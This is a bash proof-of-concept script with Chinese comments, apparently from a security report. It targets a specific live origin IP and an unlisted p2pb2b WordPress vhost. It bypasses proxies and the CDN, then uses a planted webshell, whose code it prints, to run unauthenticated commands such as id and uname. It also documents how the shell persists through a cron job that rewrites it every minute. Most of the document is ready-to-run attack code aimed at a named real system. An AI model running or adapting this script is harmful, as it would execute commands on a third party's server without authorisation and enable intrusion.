#!/usr/bin/env bash
# p2pb2b 品牌 vhost（无公网 DNS）→ 源站直连 + Host 头命中 → 第三方遗留 WebShell 未认证命令执行
# 形态：/wp-content/uploads/t35548.php ，等价 <?php echo "M35548"; system($_GET['c']); ?>
# 实测环境：源站 49.12.4.167:80，nginx，无 Cloudflare/BCyber 前置；PHP 进程 uid=995(news)
# 铁律：执行机有系统/记录代理时必须 --noproxy '*'，否则永远打在 CF 边缘上（403/301 假阴性）

ORIGIN=49.12.4.167
VHOST=testnews.p2pb2b.com
UA="${ARTEX_UA:-Mozilla/5.0}"
SHELL=/wp-content/uploads/t35548.php

C() { curl -sS --noproxy '*' -m 20 -A "$UA" -H "Host: $VHOST" -H 'X-Forwarded-Proto: https' "$@"; }

echo '=== 0) 基线：随便一个不存在的 Host（应命中 nginx 默认 server）==='
curl -sS --noproxy '*' -m 20 -A "$UA" -o /dev/null -w '%{http_code} %{size_download}\n' \
  -H "Host: zz-nosuch-vhost.invalid" "http://$ORIGIN/"

echo '=== 1) 证明 vhost 真实存在且无边缘前置（看 Server 头、有无 cf-ray）==='
C -D - -o /dev/null "http://$ORIGIN/"                 # 期望 503 维护页 / 1509B 量级
C -o /dev/null -w 'service-entrance %{http_code} %{size_download}\n' "http://$ORIGIN/service-entrance/"
C -o /dev/null -w 'wp-json %{http_code} %{size_download}\n' "http://$ORIGIN/wp-json/"

echo '=== 2) 马存在？无参请求，看固定 marker ==='
C -D - "http://$ORIGIN$SHELL"                        # 期望 200, text/html, 正文 "M35548"

echo '=== 3) 未认证命令执行（只读）==='
C "http://$ORIGIN$SHELL?c=id"
echo
C "http://$ORIGIN$SHELL?c=hostname;uname+-a"

echo '=== 4) 阴性对照：同目录随机 .php 必须 404，排除 catch-all/伪造 200 ==='
C -o /dev/null -w 'control %{http_code} %{size_download}\n' \
  "http://$ORIGIN/wp-content/uploads/zz-no-such-$RANDOM.php"

echo '=== 5) 作用域对照：换 Host 到兄弟域/主域，同路径应 404 ==='
curl -sS --noproxy '*' -m 20 -A "$UA" -H "Host: p2pb2b.com" -H 'X-Forwarded-Proto: https' \
  -o /dev/null -w 'p2pb2b.com %{http_code} %{size_download}\n' "http://$ORIGIN$SHELL"

# ── 判据 ───────────────────────────────────────────────────────────────
# 成立需同时满足：
#  a) 步骤 0 是默认 server 页（说明 Host 头真的在选 vhost，不是单一站点）；
#  b) 步骤 1 响应头 Server: nginx 且无 cf-ray/cf-cache-status（说明是源站不是边缘）；
#  c) 步骤 2 返回固定 marker（本文 "M35548"），Content-Type 为 text/html（PHP 动态处理，非静态直出）；
#  d) 步骤 3 返回 id 输出（本文 uid=995(news) gid=992(news) groups=992(news) context=system_u:system_r:httpd_t:s0）；
#  e) 步骤 4 必须 404（本文 404/548B），否则 200 可能是 catch-all 假阳性；
#  f) 步骤 5 404（本文 404/548B），说明马只在目标 vhost 的 docroot，不在其他安装里。
#
# ── 常见失败原因 ────────────────────────────────────────────────────────
# 1. 走了系统/记录代理：看到 CF 的 403/301、响应头带 cf-ray → 加 --noproxy '*' 或直接指定出口。
# 2. 用域名发起请求：该 vhost 公网 DNS 为 NXDOMAIN，或解析到 CF 边缘 → 必须直连源站 IP + -H Host。
# 3. 漏掉 -H 'X-Forwarded-Proto: https'：WordPress 会按 http 生成跳转/维护逻辑，可能 301 或返回不一致。
# 4. Host 拼错：落到默认 server（"Welcome to nginx!"）或别的品牌站点，得到 404。
# 5. 同 IP 上存在多个 WordPress 安装（本例 testnews 与 news 是两个 docroot）：在错误 Host 下请求同一路径是 404，不要误判为马已删。
#
# ── 持久化/背景 ─────────────────────────────────────────────────────────
# 该马由该站点 news 用户 crontab 每分钟执行 uploads/.p35548.sh 重写，会自愈；
# 两次请求间隔数秒返回同一 marker，说明不是一次性残留而是持续存在的第三方控制。
# 处置建议：交给甲方按其上传点溯源，不要删除/覆盖文件（会与对方自愈脚本打架，且破坏取证）。